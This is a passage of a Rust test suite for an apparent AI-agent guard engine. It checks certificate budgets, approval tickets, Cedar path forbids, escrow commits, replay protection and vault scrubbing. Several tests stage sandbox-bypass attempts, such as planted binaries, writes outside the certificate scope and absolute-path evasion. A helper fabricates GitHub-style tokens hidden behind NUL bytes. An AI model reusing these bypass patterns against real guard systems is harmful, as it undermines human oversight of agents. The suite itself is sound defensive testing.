    let parent_holder = CertAuthority::generate();
    let child_holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    // Wire request estimate is ~138B + response ~179B = ~317B per GET. Cap parent & child at 500B:
    // 1st GET consumes ~317B (<= 500B) -> Ok; 2nd GET (under delegated child lineage) reserves ~138B
    // (total ~455B <= 500B) then trips remaining ~45B live read cap -> Denied!
    let parent_cert = root
        .issue_root_with_budget(
            "org/budget/parent",
            parent_holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            2,
            Some(500),
            vec![CapabilityScope::Net {
                host_pattern: "127.0.0.1".into(),
                path_prefix: "/".into(),
                methods: vec![NetMethod::Get],
            }],
        )
        .unwrap();
    let child_cert = parent_holder
        .delegate_with_budget(
            &parent_cert,
            "org/budget/parent/child",
            child_holder.public_key_bytes(),
            now - 5,
            now + 500,
            IsolationLevel::L1,
            None,
            Some(500),
            vec![CapabilityScope::Net {
                host_pattern: "127.0.0.1".into(),
                path_prefix: "/".into(),
                methods: vec![NetMethod::Get],
            }],
        )
        .unwrap();

    let budgets = BudgetStore::open(dir.join("budgets.redb")).unwrap();
    let log_path = dir.join("audit.wlog");
    let wal = WalWriter::new(&log_path, None, 1).unwrap();
    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: Some(budgets),
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: Some(wal),
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // 1st request with parent cert succeeds (~178B <= 260B).
    let r1 = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/one"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(2000),
        cert_chain: Some(parent_cert),
        approval_ticket_id: None,
    });
    assert!(
        matches!(r1, GuardResponse::Ok { .. }),
        "expected 1st bounded request Ok, got {r1:?}"
    );

    // 2nd request with delegated child cert shares parent lineage cap (178 + 178 > 260) -> Denied!
    let r2 = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/two"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(2000),
        cert_chain: Some(child_cert),
        approval_ticket_id: None,
    });
    assert!(
        matches!(r2, GuardResponse::Denied { .. }),
        "expected 2nd request Denied by cumulative cert lineage budget, got {r2:?}"
    );

    drop(engine);
    srv.join().unwrap();

    let budget_denies = query_events(
        &log_path,
        &EventFilter {
            rule_id: Some("cert.budget_exceeded".into()),
            ..EventFilter::default()
        },
    )
    .unwrap();
    assert!(
        !budget_denies.is_empty(),
        "expected WAL PolicyDecision/ActionOutcome with rule_id=cert.budget_exceeded"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn b_h3_valid_wildcard_exec_cert_cannot_bypass_allow_workspace_binaries_or_working_dir() {
    let dir = fresh_temp_dir("b_h3_cert_no_widen");
    let outside = fresh_temp_dir("b_h3_outside");
    #[cfg(windows)]
    let (planted_name, sys_exe) = ("planted_tool.exe", "whoami.exe");
    #[cfg(not(windows))]
    let (planted_name, sys_exe) = ("planted_tool", "/usr/bin/id");

    let planted_path = dir.join(planted_name);
    std::fs::write(&planted_path, b"not-a-trusted-system-binary").unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "b-h3-no-widen"
[execution]
isolation = "L1"
allow_workspace_binaries = false
deny_scripts = false
allow_binaries = ["planted_tool", "whoami", "id"]
[filesystem]
workspace_read = ["."]
workspace_write = ["./out"]
"#,
    )
    .unwrap();

    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();
    let wildcard_cert = root
        .issue_root(
            "org/exec/wildcard",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::Exec { binary: "*".into() }],
        )
        .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // 1. Valid `Exec { binary: "*" }` cert MUST NOT bypass `allow_workspace_binaries = false`!
    let planted_resp = engine.handle_request(GuardRequest::RunTool {
        executable: format!("./{planted_name}"),
        args: vec![],
        working_dir: None,
        env_overrides: vec![],
        cert_chain: Some(wildcard_cert.clone()),
        approval_ticket_id: None,
    });
    match planted_resp {
        GuardResponse::Denied { reason, .. } => {
            assert!(
                reason.contains("allow_workspace_binaries = false"),
                "expected allow_workspace_binaries denial, got: {reason}"
            );
        }
        other => panic!(
            "valid wildcard Exec cert bypassed allow_workspace_binaries = false! got {other:?}"
        ),
    }

    // 2. Valid `Exec { binary: "*" }` cert MUST NOT bypass `working_dir` workspace containment!
    let outside_wd_resp = engine.handle_request(GuardRequest::RunTool {
        executable: sys_exe.into(),
        args: vec![],
        working_dir: Some(outside.to_string_lossy().into_owned()),
        env_overrides: vec![],
        cert_chain: Some(wildcard_cert),
        approval_ticket_id: None,
    });
    match outside_wd_resp {
        GuardResponse::Denied { reason, .. } => {
            assert!(
                reason.contains("outside authorized workspace roots"),
                "expected working_dir containment denial, got: {reason}"
            );
        }
        other => panic!("valid wildcard Exec cert bypassed working_dir containment! got {other:?}"),
    }

    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(&outside);
}

#[test]
fn b_m6_mutating_control_rpcs_require_cert_and_pop_when_armed() {
    let dir = fresh_temp_dir("b_m6_ctrl_auth");
    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    let cert = root
        .issue_root(
            "org/ctrl/agent-writer",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::FsWrite { root: ".".into() }],
        )
        .unwrap();
    let leaf_id = cert.nodes[0].claim.cert_id;

    let admin_cert = root
        .issue_root(
            "org/ctrl/operator",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::OperatorAdmin],
        )
        .unwrap();
    let admin_leaf_id = admin_cert.nodes[0].claim.cert_id;

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy: strict_policy(),
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Setup)),
        wal: None,
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    })
    .with_require_holder_pop(true);

    // Cert-less calls to PolicyReload, SessionAdvancePhase, EscrowRollback are DENIED.
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::SessionAdvancePhase {
            target_phase: SessionPhase::Run,
            cert_chain: None,
        }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowRollback { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));

    // Cert-bearing without PoP is also DENIED when require_holder_pop = true.
    let agent_reload_req = GuardRequest::PolicyReload {
        cert_chain: Some(cert.clone()),
    };
    assert!(matches!(
        engine.handle_request(agent_reload_req.clone()),
        GuardResponse::Denied { .. }
    ));

    // Non-admin FsWrite cert WITH valid PoP is STILL DENIED on PolicyReload (requires OperatorAdmin)!
    let agent_reload_digest = compute_request_pop_digest(&agent_reload_req).unwrap();
    let agent_reload_proof = holder.sign_request_proof(leaf_id, &agent_reload_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(agent_reload_req),
            cert_proof: agent_reload_proof,
        }),
        GuardResponse::Denied { .. }
    ));

    // OperatorAdmin cert without PoP is denied, and WITH valid holder PoP succeeds on PolicyReload!
    let reload_req = GuardRequest::PolicyReload {
        cert_chain: Some(admin_cert),
    };
    assert!(matches!(
        engine.handle_request(reload_req.clone()),
        GuardResponse::Denied { .. }
    ));
    let reload_digest = compute_request_pop_digest(&reload_req).unwrap();
    let reload_proof = holder.sign_request_proof(admin_leaf_id, &reload_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(reload_req),
            cert_proof: reload_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let adv_req = GuardRequest::SessionAdvancePhase {
        target_phase: SessionPhase::Run,
        cert_chain: Some(cert.clone()),
    };
    let adv_digest = compute_request_pop_digest(&adv_req).unwrap();
    let adv_proof = holder.sign_request_proof(leaf_id, &adv_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(adv_req),
            cert_proof: adv_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    // Begin + Rollback with valid PoP succeeds.
    let begin_req = GuardRequest::EscrowBegin {
        label: Some("m6".into()),
        cert_chain: Some(cert.clone()),
    };
    let begin_digest = compute_request_pop_digest(&begin_req).unwrap();
    let begin_proof = holder.sign_request_proof(leaf_id, &begin_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(begin_req),
            cert_proof: begin_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let rb_req = GuardRequest::EscrowRollback {
        cert_chain: Some(cert),
    };
    let rb_digest = compute_request_pop_digest(&rb_req).unwrap();
    let rb_proof = holder.sign_request_proof(leaf_id, &rb_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(rb_req),
            cert_proof: rb_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let _ = std::fs::remove_dir_all(&dir);
}

fn s4d_system_test_binary() -> String {
    #[cfg(windows)]
    {
        r"C:\Windows\System32\whoami.exe".to_string()
    }
    #[cfg(unix)]
    {
        for p in ["/usr/bin/id", "/bin/echo", "/usr/bin/uname"] {
            if std::path::Path::new(p).is_file() {
                return p.to_string();
            }
        }
        "id".to_string()
    }
}

fn s4d_build_synthetic_token(seed: u8) -> String {
    let mut s = String::from("gh");
    s.push('p');
    s.push('_');
    let alphabet = b"aBcDeFgHjKmNpQrStUvWxYz23456789";
    for i in 0..36u8 {
        let idx = usize::from(i.wrapping_mul(11).wrapping_add(seed)) % alphabet.len();
        s.push(alphabet[idx] as char);
    }
    s
}

#[test]
fn s4d_h1_run_tool_approval_digest_binds_cwd_and_env() {
    let dir = fresh_temp_dir("s4d_h1");
    std::fs::create_dir_all(dir.join("dir_a")).unwrap();
    std::fs::create_dir_all(dir.join("dir_b")).unwrap();
    let approvals_path = dir.join("approvals.redb");

    let sys_bin = s4d_system_test_binary();
    let sys_bin_toml = sys_bin.replace('\\', "\\\\");
    let sys_bin_name = std::path::Path::new(&sys_bin)
        .file_name()
        .unwrap()
        .to_string_lossy()
        .into_owned();

    let policy = CompiledPolicy::from_toml_str(&format!(
        r#"
version = 1
name = "s4d-h1-bind"
[execution]
isolation = "L0"
allow_binaries = ["{sys_bin_toml}", "{sys_bin_name}"]
allowed_env = ["WL_TEST_VAR"]
[filesystem]
workspace_read = ["."]
workspace_write = ["."]
[approvals]
require_on_write = false
[[approvals.require_for]]
action = "exec"
binaries = ["{sys_bin_name}"]
reason = "exec requires approval"
[provenance]
enabled = false
"#
    ))
    .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: Some(ApprovalStore::open(&approvals_path).unwrap()),
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: None,
        require_cert: false,
    });

    let ticket_id = match engine.handle_request(GuardRequest::RunTool {
        executable: sys_bin.clone(),
        args: vec![],
        working_dir: Some("dir_a".into()),
        env_overrides: vec![("WL_TEST_VAR".into(), "alpha".into())],
        cert_chain: None,
        approval_ticket_id: None,
    }) {
        GuardResponse::ApprovalRequired { ticket_id, .. } => ticket_id,
        other => panic!("expected ApprovalRequired for RunTool, got {other:?}"),
    };
    ApprovalStore::open(&approvals_path)
        .unwrap()
        .approve(ticket_id, "ops", unix_now_secs_test(), None)
        .unwrap();

    // Mutating working_dir MUST fail digest check.
    let diff_cwd = engine.handle_request(GuardRequest::RunTool {
        executable: sys_bin.clone(),
        args: vec![],
        working_dir: Some("dir_b".into()),
        env_overrides: vec![("WL_TEST_VAR".into(), "alpha".into())],
        cert_chain: None,
        approval_ticket_id: Some(ticket_id),
    });
    assert!(
        matches!(diff_cwd, GuardResponse::Denied { .. }),
        "changing working_dir must invalidate RunTool approval ticket, got {diff_cwd:?}"
    );

    // Mutating resolved env_overrides MUST fail digest check.
    let diff_env = engine.handle_request(GuardRequest::RunTool {
        executable: sys_bin.clone(),
        args: vec![],
        working_dir: Some("dir_a".into()),
        env_overrides: vec![("WL_TEST_VAR".into(), "beta".into())],
        cert_chain: None,
        approval_ticket_id: Some(ticket_id),
    });
    assert!(
        matches!(diff_env, GuardResponse::Denied { .. }),
        "changing env_overrides must invalidate RunTool approval ticket, got {diff_env:?}"
    );

    // Exact original working_dir + env_overrides succeeds!
    let ok = engine.handle_request(GuardRequest::RunTool {
        executable: sys_bin,
        args: vec![],
        working_dir: Some("dir_a".into()),
        env_overrides: vec![("WL_TEST_VAR".into(), "alpha".into())],
        cert_chain: None,
        approval_ticket_id: Some(ticket_id),
    });
    assert!(
        matches!(ok, GuardResponse::Ok { .. }),
        "exact approved RunTool must succeed, got {ok:?}"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4d_h2_escrow_commit_enforces_cert_fs_write_and_fs_delete_attenuation() {
    use wardline_guard::protocol::EscrowBeginPayload;

    let dir = fresh_temp_dir("s4d_h2");
    std::fs::create_dir_all(dir.join("out/allowed")).unwrap();
    std::fs::create_dir_all(dir.join("out/other")).unwrap();
    std::fs::write(dir.join("out/allowed/del_ok.txt"), b"ok-del").unwrap();
    std::fs::write(dir.join("out/other/del_no.txt"), b"no-del").unwrap();
    let log_path = dir.join("audit.wlog");

    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    let narrow_write_cert = root
        .issue_root(
            "org/agents/narrow-writer",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::FsWrite {
                root: "./out/allowed".into(),
            }],
        )
        .unwrap();
    let narrow_delete_cert = root
        .issue_root(
            "org/agents/narrow-deleter",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::FsDelete {
                root: "./out/allowed".into(),
            }],
        )
        .unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "s4d-h2-escrow-scope"
[execution]
isolation = "L0"
[filesystem]
workspace_read = ["."]
workspace_write = ["./out"]
workspace_mode = "escrow"
[approvals]
require_on_write = false
[provenance]
enabled = false
"#,
    )
    .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: Some(WalWriter::new(&log_path, None, 1).unwrap()),
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // 1. Write inside out/other in shadow dir, attempt commit with cert restricted to ./out/allowed -> DENIED!
    let begin: EscrowBeginPayload = match engine.handle_request(GuardRequest::EscrowBegin {
        label: Some("narrow-write".into()),
        cert_chain: Some(narrow_write_cert.clone()),
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected EscrowBegin Ok, got {other:?}"),
    };
    let shadow = std::path::PathBuf::from(&begin.shadow_dir);
    std::fs::write(shadow.join("out/other/escaped.txt"), b"outside-cert-scope").unwrap();

    let commit_denied = engine.handle_request(GuardRequest::EscrowCommit {
        approval_ticket_id: None,
        cert_chain: Some(narrow_write_cert.clone()),
    });
    assert!(
        matches!(commit_denied, GuardResponse::Denied { .. }),
        "EscrowCommit outside cert FsWrite root must be denied, got {commit_denied:?}"
    );
    assert!(!dir.join("out/other/escaped.txt").exists());
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowRollback {
            cert_chain: Some(narrow_write_cert.clone()),
        }),
        GuardResponse::Ok { .. }
    ));

    // 2. Delete inside out/other denied by FsDelete cert scoped to ./out/allowed; delete inside ./out/allowed succeeds!
    let begin2: EscrowBeginPayload = match engine.handle_request(GuardRequest::EscrowBegin {
        label: Some("narrow-delete".into()),
        cert_chain: Some(narrow_write_cert.clone()),
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected EscrowBegin Ok, got {other:?}"),
    };
    let shadow2 = std::path::PathBuf::from(&begin2.shadow_dir);
    std::fs::remove_file(shadow2.join("out/other/del_no.txt")).unwrap();
    let del_other_denied = engine.handle_request(GuardRequest::EscrowCommit {
        approval_ticket_id: None,
        cert_chain: Some(narrow_delete_cert.clone()),
    });
    assert!(matches!(del_other_denied, GuardResponse::Denied { .. }));
    assert!(dir.join("out/other/del_no.txt").exists());

    // Restore out/other/del_no.txt in shadow and delete out/allowed/del_ok.txt -> FsDelete cert succeeds!
    std::fs::write(shadow2.join("out/other/del_no.txt"), b"no-del").unwrap();
    std::fs::remove_file(shadow2.join("out/allowed/del_ok.txt")).unwrap();
    let del_ok = engine.handle_request(GuardRequest::EscrowCommit {
        approval_ticket_id: None,
        cert_chain: Some(narrow_delete_cert),
    });
    assert!(
        matches!(del_ok, GuardResponse::Ok { .. }),
        "EscrowCommit delete inside cert FsDelete root must succeed, got {del_ok:?}"
    );
    assert!(!dir.join("out/allowed/del_ok.txt").exists());
    assert!(dir.join("out/other/del_no.txt").exists());

    drop(engine);
    let scope_denies = query_events(
        &log_path,
        &EventFilter {
            rule_id: Some("cert.scope_denied".into()),
            ..EventFilter::default()
        },
    )
    .unwrap();
    assert!(!scope_denies.is_empty());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4d_h3_cedar_blocks_relative_absolute_escrow_and_escrow_commit_aliases() {
    use base64::engine::general_purpose::STANDARD as B64;
    use base64::Engine;
    use wardline_guard::protocol::EscrowBeginPayload;
    use wardline_policy::CedarEvaluator;

    let dir = fresh_temp_dir("s4d_h3");
    let out_dir = dir.join("out");
    std::fs::create_dir_all(&out_dir).unwrap();
    std::fs::write(out_dir.join("secret.txt"), b"top-secret").unwrap();
    std::fs::write(out_dir.join("keep_me.txt"), b"do-not-delete").unwrap();
    std::fs::write(out_dir.join("public.txt"), b"ok-public").unwrap();

    let abs_blocked_write = out_dir
        .join("blocked_write.txt")
        .to_string_lossy()
        .replace('\\', "\\\\");
    let cedar_src = format!(
        r#"
permit(principal == Wardline::Principal::"agent", action == Wardline::Action::"fs_read", resource);
permit(principal == Wardline::Principal::"agent", action == Wardline::Action::"fs_write", resource);
permit(principal == Wardline::Principal::"agent", action == Wardline::Action::"fs_delete", resource);
forbid(principal, action == Wardline::Action::"fs_read", resource == Wardline::Path::"out/secret.txt");
forbid(principal, action == Wardline::Action::"fs_write", resource == Wardline::Path::"{abs_blocked_write}");
forbid(principal, action == Wardline::Action::"fs_delete", resource == Wardline::Path::"out/keep_me.txt");
"#
    );
    let cedar = CedarEvaluator::from_cedar_str(&cedar_src).unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "s4d-h3-cedar"
[execution]
isolation = "L0"
[filesystem]
workspace_read = ["."]
workspace_write = ["./out"]
workspace_mode = "escrow"
[approvals]
require_on_write = false
[provenance]
enabled = false
"#,
    )
    .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: None,
        require_cert: false,
    })
    .with_cedar(cedar);

    // 1. Reading relative-forbidden file via ABSOLUTE path MUST be denied!
    let abs_read = engine.handle_request(GuardRequest::BrokerFileRead {
        path: out_dir.join("secret.txt").to_string_lossy().into_owned(),
        max_bytes: None,
        as_opaque_handle: false,
        allowed_hosts: vec![],
        allow_fs_write: None,
        cert_chain: None,
    });
    assert!(
        matches!(abs_read, GuardResponse::Denied { .. }),
        "absolute path must not bypass relative Cedar forbid, got {abs_read:?}"
    );

    // 2. Open escrow: reading relative-forbidden file and writing absolute-forbidden file via relative path MUST BOTH be denied!
    let begin: EscrowBeginPayload = match engine.handle_request(GuardRequest::EscrowBegin {
        label: Some("cedar-escrow".into()),
        cert_chain: None,
    }) {
        GuardResponse::Ok { payload } => serde_json::from_value(payload).unwrap(),
        other => panic!("expected EscrowBegin Ok, got {other:?}"),
    };
    let shadow = std::path::PathBuf::from(&begin.shadow_dir);

    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileRead {
            path: "out/secret.txt".into(),
            max_bytes: None,
            as_opaque_handle: false,
            allowed_hosts: vec![],
            allow_fs_write: None,
            cert_chain: None,
        }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileWrite {
            path: "out/blocked_write.txt".into(),
            content_b64: B64.encode(b"bypass"),
            append: false,
            cert_chain: None,
            approval_ticket_id: None,
        }),
        GuardResponse::Denied { .. }
    ));

    // 3. Planting forbidden write or forbidden delete directly in shadow_dir MUST be blocked on EscrowCommit!
    std::fs::write(shadow.join("out/blocked_write.txt"), b"direct-shadow-write").unwrap();
    let commit_bad_write = engine.handle_request(GuardRequest::EscrowCommit {
        approval_ticket_id: None,
        cert_chain: None,
    });
    assert!(
        matches!(commit_bad_write, GuardResponse::Denied { .. }),
        "EscrowCommit must enforce Cedar FsWrite forbid, got {commit_bad_write:?}"
    );
    assert!(!out_dir.join("blocked_write.txt").exists());
    std::fs::remove_file(shadow.join("out/blocked_write.txt")).unwrap();

    std::fs::remove_file(shadow.join("out/keep_me.txt")).unwrap();
    let commit_bad_del = engine.handle_request(GuardRequest::EscrowCommit {
        approval_ticket_id: None,
        cert_chain: None,
    });
    assert!(
        matches!(commit_bad_del, GuardResponse::Denied { .. }),
        "EscrowCommit must enforce Cedar FsDelete forbid, got {commit_bad_del:?}"
    );
    assert!(out_dir.join("keep_me.txt").exists());

    // Restore keep_me.txt and write permitted out/ok.txt -> EscrowCommit succeeds!
    std::fs::write(shadow.join("out/keep_me.txt"), b"do-not-delete").unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileWrite {
            path: "out/ok.txt".into(),
            content_b64: B64.encode(b"allowed-cedar"),
            append: false,
            cert_chain: None,
            approval_ticket_id: None,
        }),
        GuardResponse::Ok { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowCommit {
            approval_ticket_id: None,
            cert_chain: None,
        }),
        GuardResponse::Ok { .. }
    ));
    assert_eq!(
        std::fs::read(out_dir.join("ok.txt")).unwrap(),
        b"allowed-cedar"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4d_h5_subagent_list_requires_admin_and_pop_cache_never_evicts_unexpired() {
    let dir = fresh_temp_dir("s4d_h5");
    std::fs::write(dir.join("ok.txt"), b"hello").unwrap();
    let log_path = dir.join("audit.wlog");

    let root = CertAuthority::generate();
    let holder_a = CertAuthority::generate();
    let holder_b = CertAuthority::generate();
    let admin_holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    let cert_a = root
        .issue_root(
            "org/agents/a",
            holder_a.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::FsRead { root: ".".into() }],
        )
        .unwrap();
    let cert_b = root
        .issue_root(
            "org/agents/b",
            holder_b.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::FsRead { root: ".".into() }],
        )
        .unwrap();
    let admin_cert = root
        .issue_root(
            "org/ops/admin",
            admin_holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L0,
            None,
            1,
            vec![CapabilityScope::OperatorAdmin],
        )
        .unwrap();

    let leaf_a = cert_a.nodes[0].claim.cert_id;
    let leaf_b = cert_b.nodes[0].claim.cert_id;
    let leaf_admin = admin_cert.nodes[0].claim.cert_id;

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "s4d-h5-pop"
[execution]
isolation = "L0"
[filesystem]
workspace_read = ["."]
[provenance]
enabled = false
"#,
    )
    .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: Some(WalWriter::new(&log_path, None, 1024).unwrap()),
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    })
    .with_require_holder_pop(true);

    // 1. SubagentList requires OperatorAdmin; non-admin cert MUST be denied!
    let non_admin_list = GuardRequest::SubagentList {
        cert_chain: Some(cert_a.clone()),
    };
    let d_na = compute_request_pop_digest(&non_admin_list).unwrap();
    let p_na = holder_a.sign_request_proof(leaf_a, &d_na, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(non_admin_list),
            cert_proof: p_na,
        }),
        GuardResponse::Denied { .. }
    ));

    // 2. Partitioned PoP replay table: fill all 2,048 nonces for admin_cert (fast, zero WAL fsyncs per Ok)
    //    -> 2,049th fails closed with cert.pop_replay_cache_full,
    //    nonce #0 STILL fails replay (never evicted!), and cert_b is completely unaffected!
    let admin_list_fill = GuardRequest::SubagentList {
        cert_chain: Some(admin_cert),
    };
    let digest_admin = compute_request_pop_digest(&admin_list_fill).unwrap();
    let first_proof_admin = admin_holder.sign_request_proof(leaf_admin, &digest_admin, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(admin_list_fill.clone()),
            cert_proof: first_proof_admin.clone(),
        }),
        GuardResponse::Ok { .. }
    ));
    // First admin call above already inserted 1 nonce; insert remaining 2,047 (total 2,048).
    for _ in 2..=2_048 {
        let proof = admin_holder.sign_request_proof(leaf_admin, &digest_admin, now);
        assert!(matches!(
            engine.handle_request(GuardRequest::Authenticated {
                request: Box::new(admin_list_fill.clone()),
                cert_proof: proof,
            }),
            GuardResponse::Ok { .. }
        ));
    }

    // 2,049th unexpired nonce for admin_cert fails closed (cert.pop_replay_cache_full).
    let overflow_proof = admin_holder.sign_request_proof(leaf_admin, &digest_admin, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(admin_list_fill.clone()),
            cert_proof: overflow_proof,
        }),
        GuardResponse::Denied { .. }
    ));

    // Replaying first_proof_admin MUST still be caught as replay!
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(admin_list_fill),
            cert_proof: first_proof_admin,
        }),
        GuardResponse::Denied { .. }
    ));

    // Cert B has its own partition -> succeeds cleanly even while Cert A's table is full!
    let read_b = GuardRequest::BrokerFileRead {
        path: "ok.txt".into(),
        max_bytes: None,
        as_opaque_handle: false,
        allowed_hosts: vec![],
        allow_fs_write: None,
        cert_chain: Some(cert_b),
    };
    let digest_b = compute_request_pop_digest(&read_b).unwrap();
    let proof_b = holder_b.sign_request_proof(leaf_b, &digest_b, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(read_b),
            cert_proof: proof_b,
        }),
        GuardResponse::Ok { .. }
    ));

    drop(engine);
    let cache_full = query_events(
        &log_path,
        &EventFilter {
            rule_id: Some("cert.pop_replay_cache_full".into()),
            ..EventFilter::default()
        },
    )
    .unwrap();
    assert!(!cache_full.is_empty());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4d_h8_m1_c_h5_vault_scrub_before_opaque_nul_bypass_scopes_and_read_cap() {
    use base64::engine::general_purpose::STANDARD as B64;
    use base64::Engine;
    use wardline_guard::protocol::{FileReadPayload, OpaqueMintPayload};

    let dir = fresh_temp_dir("s4d_h8_m1");
    std::fs::create_dir_all(dir.join("out")).unwrap();

    let vault_secret = "wl_vault_reg_secret_s4d_h8_998877";
    let vault = VaultStore::open(&dir.join("vault")).unwrap();
    vault
        .store_secret(
            SecretGrant {
                grant_id: "h8_grant".into(),
                host_pattern: "api.example.com".into(),
                path_prefix: "/".into(),
                header_name: "Authorization".into(),
                value_prefix: "Bearer ".into(),
                methods: vec!["GET".into()],
                expires_at_unix: None,
            },
            vault_secret.as_bytes(),
        )
        .unwrap();

    std::fs::write(
        dir.join("has_vault.txt"),
        format!("prefix {vault_secret} suffix"),
    )
    .unwrap();

    let syn_tok = s4d_build_synthetic_token(77);
    let mut nul_payload = b"\x00header ".to_vec();
    nul_payload.extend_from_slice(syn_tok.as_bytes());
    nul_payload.extend_from_slice(b" tail");
    std::fs::write(dir.join("nul_secret.bin"), &nul_payload).unwrap();

    let big_file = vec![b'A'; 12 * 1024 * 1024];
    std::fs::write(dir.join("big.bin"), &big_file).unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "s4d-h8-m1"
[execution]
isolation = "L0"
[filesystem]
workspace_read = ["."]
workspace_write = ["./out"]
[approvals]
require_on_write = false
[provenance]
enabled = false
"#,
    )
    .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy: policy.clone(),
        base_dir: dir.clone(),
        vault: Some(vault),
